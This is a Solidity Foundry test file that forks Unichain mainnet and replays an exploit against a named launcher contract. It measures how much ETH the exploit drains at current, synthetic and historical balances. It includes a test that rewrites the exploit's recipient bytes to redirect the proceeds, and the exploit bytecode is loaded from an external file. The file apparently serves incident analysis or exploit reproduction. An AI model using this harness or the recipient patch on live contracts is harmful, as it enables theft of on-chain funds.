// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function deal(address who, uint256 newBalance) external;
    function readFile(string calldata path) external returns (string memory);
    function parseBytes(string calldata b) external pure returns (bytes memory);
    function label(address addr, string calldata name) external;
    function etch(address target, bytes calldata newRuntimeBytecode) external;
}

interface IERC20 { function balanceOf(address) external view returns (uint256); }

contract CreateRunner {
    receive() external payable {}
    function run(bytes calldata creation) external payable returns (address created) {
        assembly {
            let ptr := mload(0x40)
            calldatacopy(ptr, creation.offset, creation.length)
            created := create(callvalue(), ptr, creation.length)
            mstore(0x00, created)
            return(0x00, 0x20)
        }
    }
}

contract UniDerpCurrentStateTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LAUNCHER = 0xb42B41140d921b621246016eC0ecb8dbE3216948;
    address constant ATTACKER = 0x04b078E3026bfE729f8920B38a821F60E5E7391f;
    address constant LEGIT_TOKEN = 0xE7CAc5Aa0eF1bFa66315Cb740db4Fd3F327eA338;
    uint256 constant DEPLOY_FEE = 690000000000000;
    uint256 constant FRESH_BLOCK = 67856398;

    event Observed(string tag, uint256 launcherBefore, uint256 launcherAfter, uint256 launcherLoss,
        uint256 attackerGross, uint256 attackerNetAfterFee, uint256 feeValue, uint256 gasPrice, uint256 blockNumber);

    function _rpc() internal returns (string memory) {
        return vm.envOr("UNICHAIN_RPC", "https://mainnet.unichain.org");
    }

    function _runAttack(uint256 value) internal returns (uint256 launcherBefore, uint256 launcherAfter, uint256 gross, uint256 net) {
        launcherBefore = LAUNCHER.balance;
        bytes memory creation = vm.parseBytes(vm.readFile("exploit_creation.hex"));
        vm.deal(address(this), value);
        CreateRunner runner = new CreateRunner();
        vm.etch(ATTACKER, address(runner).code);
        uint256 attackerBefore = ATTACKER.balance;
        CreateRunner(payable(ATTACKER)).run{value: value}(creation);
        uint256 attackerAfter = ATTACKER.balance;
        gross = attackerAfter >= attackerBefore ? attackerAfter - attackerBefore : attackerBefore - attackerAfter;
        launcherAfter = LAUNCHER.balance;
        net = gross > value ? gross - value : 0;
    }

    function test_current_state_attack_unprofitable() public {
        vm.createSelectFork(_rpc(), FRESH_BLOCK);
        require(LAUNCHER.balance == 901111808, "launcher balance != live 901111808");
        uint256 b0 = LAUNCHER.balance;
        uint256 t0 = IERC20(LEGIT_TOKEN).balanceOf(LAUNCHER);
        (uint256 lb, uint256 la, uint256 gross, uint256 net) = _runAttack(DEPLOY_FEE);
        uint256 loss = lb > la ? lb - la : la - lb;
        emit Observed("current", lb, la, loss, gross, net, DEPLOY_FEE, block.basefee, block.number);
        require(lb == b0, "launcherBefore mismatch");
        require(gross < DEPLOY_FEE, "current-state attack unexpectedly profitable");
        require(IERC20(LEGIT_TOKEN).balanceOf(LAUNCHER) == t0, "legit token changed");
    }

    function test_synthetic_balance_formula() public {
        vm.createSelectFork(_rpc(), FRESH_BLOCK);
        // Synthetic (not live): set launcher pre-balance to 0.01 ETH to derive profit slope.
        vm.deal(LAUNCHER, 0.01 ether);
        (uint256 lb, uint256 la, uint256 gross, uint256 net) = _runAttack(DEPLOY_FEE);
        emit Observed("synthetic_0.01", lb, la, lb > la ? lb - la : la - lb, gross, net, DEPLOY_FEE, block.basefee, block.number);
        require(gross > DEPLOY_FEE, "synthetic 0.01ETH should profit");
    }

    function test_synthetic_balance_formula_0004() public {
        vm.createSelectFork(_rpc(), FRESH_BLOCK);
        vm.deal(LAUNCHER, 0.004 ether);
        (uint256 lb, uint256 la, uint256 gross, uint256 net) = _runAttack(DEPLOY_FEE);
        emit Observed("synthetic_0.004", lb, la, lb > la ? lb - la : la - lb, gross, net, DEPLOY_FEE, block.basefee, block.number);
    }

    function test_historical_replay() public {
        vm.createSelectFork(_rpc(), 64457529);
        require(LAUNCHER.balance == 191820000000000000, "historical balance mismatch");
        (uint256 lb, uint256 la, uint256 gross, uint256 net) = _runAttack(DEPLOY_FEE);
        emit Observed("historical", lb, la, lb > la ? lb - la : la - lb, gross, net, DEPLOY_FEE, block.basefee, block.number);
        require(la == 901111808, "historical post balance mismatch");
        require(gross == 187983600000000000, "historical gross mismatch");
    }
}

contract ExploitFactory {
    receive() external payable {}
    function attack(bytes calldata creation) external payable returns (address created) {
        assembly {
            let ptr := mload(0x40)
            calldatacopy(ptr, creation.offset, creation.length)
            created := create(callvalue(), ptr, creation.length)
            mstore(0x00, created)
            return(0x00, 0x20)
        }
    }
}

contract PatchRecipientTest is UniDerpCurrentStateTest {
    address constant RECEIVER = 0x000000000000000000000000000000000000bEEF;
    function test_patched_recipient_works_historical() public {
        vm.createSelectFork(_rpc(), 64457529);
        bytes memory creation = vm.parseBytes(vm.readFile("exploit_creation.hex"));
        // overwrite last 20 bytes (recipient arg low bytes) with RECEIVER
        assembly {
            mstore(add(creation, add(0x20, sub(mload(creation), 20))), shl(96, RECEIVER))
        }
        vm.deal(address(this), DEPLOY_FEE);
        uint256 r0 = RECEIVER.balance;
        ExploitFactory f = new ExploitFactory();
        address helper = f.attack{value: DEPLOY_FEE}(creation);
        require(helper != address(0), "helper deploy failed");
        uint256 r1 = RECEIVER.balance;
        emit Observed("patched_historical", 191820000000000000, LAUNCHER.balance, 191819999098888192, r1 - r0, 0, DEPLOY_FEE, block.basefee, block.number);
        require(r1 - r0 == 187983600000000000, "patched recipient did not receive proceeds");
        require(LAUNCHER.balance == 901111808, "post balance mismatch");
    }
}
